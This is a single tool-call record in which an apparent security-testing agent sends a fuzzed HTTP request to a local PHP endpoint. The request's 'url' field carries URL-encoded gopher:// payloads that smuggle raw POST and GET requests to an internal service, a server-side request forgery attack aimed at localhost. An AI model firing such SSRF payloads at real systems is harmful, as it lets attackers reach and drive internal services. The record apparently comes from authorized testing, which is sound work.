# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":2,"fuzztag":true,"max-requests":2,"packet":"POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}","variables":{"u":["gopher%3A%2F%2F127.0.0.1%3A4455%2F_POST%20%2Fsku_process%20HTTP%2F1.1%0D%0AHost%3A%20127.0.0.1%0D%0AContent-Type%3A%20application%2Fx-www-form-urlencoded%0D%0AContent-Length%3A%2014%0D%0A%0D%0Adata%3DHELLOWORLD","gopher%3A%2F%2F127.0.0.1%3A4455%2F_GET%20%2Fsku_transfer%20HTTP%2F1.1%0D%0AHost%3A%20127.0.0.1%0D%0A%0D%0A"]}},"identifier":"ssrf_gopher_post"}
```

